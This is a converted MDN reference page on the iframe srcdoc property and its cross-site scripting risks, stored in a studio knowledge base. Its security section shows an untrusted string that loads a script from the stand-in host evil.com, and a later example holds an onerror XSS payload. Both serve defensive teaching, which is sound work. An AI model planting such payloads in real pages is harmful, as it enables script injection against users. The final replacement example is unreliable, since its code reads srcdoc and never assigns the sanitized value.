---
title: 'MDN — HTMLIFrameElement: srcdoc property'
date: '2026-10-24'
tags:
- research
- studio-knowledge
- mdn
type: imported-reference
source_url: https://developer.mozilla.org/en-US/docs/Web/API/HTMLIFrameElement/srcdoc
source_revision: c6a89971a820ca6b76479a7ffc1b32c09aae2415
source_sha256: be9a69789cd884363aa2c3b1e84c6775338ec5d288d57bb82f92739c14b6862d
review_status: automatically-converted; not individually manually studied
implementation_status: examples not executed
license: CC-BY-SA-2.5 prose; code terms depend on original date
platform: Web APIs and studio tooling; not Roblox APIs
source_prose_words: 852
---

# MDN — HTMLIFrameElement: srcdoc property

Related: [Topic index](INDEX.md) · [Scope and conversion guide](../READ%20ME.md) · [HTMLIFrameElement](Web-API-HTMLIFrameElement--cd95a900af.md) · [TrustedHTML](Web-API-TrustedHTML--01fbf117c1.md) · [Trusted Types API](Web-API-Trusted_Types_API--9ff0a779ed.md) · [`<body>` HTML document body element](../web-html/Web-HTML-Reference-Elements-body--4ad1ad4015.md) · [`<html>` HTML document root element](../web-html/Web-HTML-Reference-Elements-html--8e0215d858.md) · [`<iframe>` HTML inline frame element](../web-html/Web-HTML-Reference-Elements-iframe--10294105bd.md)

> **Evidence:** licensed primary reference, automatically converted from a pinned source. Not a manual study or a tested SMASH implementation. Web-specific syntax must not be pasted into Luau.

## Attribution and scope

Original authors: **MDN contributors**. [Canonical page](https://developer.mozilla.org/en-US/docs/Web/API/HTMLIFrameElement/srcdoc) · [Pinned source](https://github.com/mdn/content/blob/c6a89971a820ca6b76479a7ffc1b32c09aae2415/files/en-us/web/api/htmliframeelement/srcdoc/index.md) · [Contributor history](https://github.com/mdn/content/commits/c6a89971a820ca6b76479a7ffc1b32c09aae2415/files/en-us/web/api/htmliframeelement/srcdoc/index.md).

Prose and this converted prose derivative: [CC BY-SA 2.5](https://creativecommons.org/licenses/by-sa/2.5/). Code examples have date-dependent CC0 or MIT terms; [complete upstream license](../Records/MDN-LICENSE.txt). Changes: local navigation, provenance metadata, template fallbacks and linked rather than copied media. Dynamic compatibility tables and executable samples are not bundled.

- page-type: `web-api-instance-property`
- browser-compat: `api.HTMLIFrameElement.srcdoc`

## Reference text

> [!WARNING]
> This property parses its input as HTML, writing the result into the frame's DOM.
> APIs like this are known as [injection sinks](Web-API-Trusted_Types_API--9ff0a779ed.md), and are potentially a vector for [cross-site scripting (XSS)](../web-security/Web-Security-Attacks-XSS--a8a80c2560.md) attacks, if the input originally came from an attacker.
>
> You can mitigate this risk by always assigning `TrustedHTML` objects instead of strings and [enforcing trusted types](Web-API-Trusted_Types_API--9ff0a779ed.md).
> See [Security considerations](#security_considerations) for more information.

The **`srcdoc`** property of the [HTMLIFrameElement](Web-API-HTMLIFrameElement--cd95a900af.md) interface gets or sets the inline HTML markup of the frame's document.

This reflects the [`srcdoc`](../web-html/Web-HTML-Reference-Elements-iframe--10294105bd.md) attribute of the [iframe](../web-html/Web-HTML-Reference-Elements-iframe--10294105bd.md).

## Value

Getting the property returns a string containing the HTML serialization of the frame's document.
This is `undefined` if the value is not set.

Setting the property accepts either a [TrustedHTML](Web-API-TrustedHTML--01fbf117c1.md) object or a string.
It parses this input as an HTML document and replaces the content of the frame with the result.

### Exceptions

- [TypeError](../web-javascript/Web-JavaScript-Reference-Global_Objects-TypeError--6d994e6ace.md)
  - : Thrown if the property is set to a string when [Trusted Types](Web-API-Trusted_Types_API--9ff0a779ed.md) are [enforced by a CSP](Web-API-Trusted_Types_API--9ff0a779ed.md) and no default policy is defined.

## Description

The **`srcdoc`** property reflects the content of the `<iframe>` element's [`srcdoc`](../web-html/Web-HTML-Reference-Elements-iframe--10294105bd.md) attribute, and can be used to set or get the HTML document belonging to the [iframe](../web-html/Web-HTML-Reference-Elements-iframe--10294105bd.md).

When setting the property the input should define a valid HTML document, including the [doctype directive](https://developer.mozilla.org/en-US/docs/Glossary/doctype), [html](../web-html/Web-HTML-Reference-Elements-html--8e0215d858.md), [body](../web-html/Web-HTML-Reference-Elements-body--4ad1ad4015.md), and other tags.
Note though, that browsers are usually tolerant of invalid markup, and most should attempt to render input that contains only body content.

Any markup supported by the browser will be parsed/serialized, including [Shadow roots](https://developer.mozilla.org/en-US/docs/Glossary/shadow%20tree).

Note that if this is set, it will override any value set in the [src](https://developer.mozilla.org/en-US/docs/Web/API/HTMLIFrameElement/src) property.

### Security considerations

The `srcdoc` property allows absolutely any HTML markup to run in a frame by default.
If the frame is not sandboxed using the Content Security Property (CSP) [`sandbox` directive](../web-http/Web-HTTP-Reference-Headers-Content-Security-Policy-sandbox--b91c991e44.md) (or is sandboxed but includes the [`allow-same-origin`](../web-http/Web-HTTP-Reference-Headers-Content-Security-Policy-sandbox--b91c991e44.md) value) then it will be same-origin with the parent.
This means that the frame will have complete access to the parent DOM and resources, and visa versa.

This is a significant vector for [cross-site scripting (XSS)](../web-security/Web-Security-Attacks-XSS--a8a80c2560.md) attacks if potentially unsafe strings provided by a user are injected into a frame without first being sanitized.
Consider the following code where a string of HTML from a user might be passed into a frame that is then added to the document.

```js
const untrustedStringFromUser = `<!doctype html><script src="http://evil.com/naughty.js"></script>`;
const iframe = document.createElement("iframe");
iframe.srcdoc = untrustedStringFromUser;
document.body.appendChild(iframe);
```

If the frame is not expected to need access to your parent document, you can mitigate the risk by using a CSP sandbox without the `allow-same-origin` value.
The frame will then be treated as a cross-origin resource, and attacks will be significantly restricted.
You can also use a more general CSP to restrict the locations from which scripts and other resources are allowed to be fetched.

You can further reduce the risk by always assigning [TrustedHTML](Web-API-TrustedHTML--01fbf117c1.md) objects instead of strings, and [enforcing trusted type](Web-API-Trusted_Types_API--9ff0a779ed.md) using the [`require-trusted-types-for`](../web-http/Web-HTTP-Reference-Headers-Content-Security-Policy-require-truste--fc23fc9aef.md) CSP directive.
This ensures that the input is passed through a transformation function, which has the chance to [sanitize](../web-security/Web-Security-Attacks-XSS--a8a80c2560.md) the input to remove potentially dangerous markup before it is injected.

## Examples

### Reading the HTML from an iframe

Reading `srcdoc` causes the user agent to serialize the iframe's document.

Given the following HTML:

```html
<iframe
  id="example"
  srcdoc="<!doctype html><body><p>Hello World!</p></body>"></iframe>
```

You can get and log the markup as shown:

```js
const frame = document.querySelector("#example");
const frameDoc = frame.srcdoc;
console.log(frameDoc); // "<!doctype html><body><p>Hello World!</p></body>"
```

### Replacing the frame inline source

In this example we'll replace a frame's document by assigning HTML to its `srcdoc` property.
To mitigate the risk of XSS, we'll first create a `TrustedHTML` object from the string containing the HTML, and then assign that object to `srcdoc`.

Trusted types are not yet supported on all browsers, so first we define the [trusted types tinyfill](Web-API-Trusted_Types_API--9ff0a779ed.md).
This acts as a transparent replacement for the Trusted Types JavaScript API:

```js
if (typeof trustedTypes === "undefined")
  trustedTypes = { createPolicy: (n, rules) => rules };
```

Next we create a [TrustedTypePolicy](https://developer.mozilla.org/en-US/docs/Web/API/TrustedTypePolicy) that defines a [createHTML()](https://developer.mozilla.org/en-US/docs/Web/API/TrustedTypePolicy/createHTML) for transforming an input string into [TrustedHTML](Web-API-TrustedHTML--01fbf117c1.md) instances.
Commonly, implementations of `createHTML()` use a library such as [DOMPurify](https://github.com/cure53/DOMPurify) to sanitize the input, as shown below:

```js
const policy = trustedTypes.createPolicy("my-policy", {
  createHTML: (input) => DOMPurify.sanitize(input),
});
```

Then we use this `policy` object to create a `TrustedHTML` object from the potentially unsafe input string, and assign the result to the element:

```js
// The potentially malicious string
const untrustedString =
  "<!doctype html><body><p>I might be XSS</p><img src='x' onerror='alert(1)'></body>";

// Create a TrustedHTML instance using the policy
const trustedHTML = policy.createHTML(untrustedString);

// Inject the TrustedHTML (which contains a trusted string)
const frame = document.querySelector("#example");
const frameDoc = frame.srcdoc;
```

> [!WARNING]
> While you can directly assign a string to `srcdoc`, this is a [security risk](#security_considerations) if the string to be inserted might contain potentially malicious content.
> You should use `TrustedHTML` to ensure that the content is sanitized before it is inserted, and you should set a CSP header to [enforce trusted types](Web-API-Trusted_Types_API--9ff0a779ed.md).

## Specifications

[Specification links — open upstream](https://developer.mozilla.org/en-US/docs/Web/API/HTMLIFrameElement/srcdoc)

## Browser compatibility

[Browser compatibility table — open upstream](https://developer.mozilla.org/en-US/docs/Web/API/HTMLIFrameElement/srcdoc)
